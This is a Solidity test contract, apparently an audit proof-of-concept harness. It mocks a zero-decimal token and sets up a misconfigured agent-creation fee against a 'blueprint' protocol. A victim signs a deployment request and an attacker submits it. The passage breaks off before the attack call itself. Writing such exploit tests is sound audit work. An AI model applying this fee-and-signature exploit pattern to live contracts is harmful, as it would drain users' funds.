// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract ZeroDecimalToken_9113_L11_r1 is MockERC20 {
    function decimals() public pure returns (uint8) {
        return 0;
    }
}

contract Exploit_9113_L11_r1 is ExhibitHarness {
    ZeroDecimalToken_9113_L11_r1 internal token;
    address internal victim;
    address internal attacker;

    bytes32 internal constant PROJECT_ID = keccak256("zero-decimal-project");
    string internal constant BASE64_PROPOSAL = "proposal";
    string internal constant SERVER_URL = "app.crestal.network";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_victim_signature", 1);

        token = new ZeroDecimalToken_9113_L11_r1();
        victim = vm.addr(0xB0B);
        attacker = vm.addr(0xA77AC);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(token));

        // Admin registers the 0-decimal token and sets the create-agent cost to 1e18 (intended 1 token).
        blueprint.addPaymentAddress(address(token));
        blueprint.setCreateAgentTokenCost(address(token), 1e18);

        // Victim holds 1e18 base units (1e18 whole tokens for a 0-decimal token) and approves the protocol.
        token.mint(victim, 1e18);
        vm.prank(victim);
        token.approve(address(blueprint), 1e18);

        // Victim signs a deployment request; attacker submits it.
        bytes32 digest = blueprint.getRequestDeploymentDigest(PROJECT_ID, BASE64_PROPOSAL, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xB0B, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 victimBefore = token.balanceOf(victim);
        uint256 feeBefore = token.balanceOf(blueprint.feeCollectionWalletAddress());

       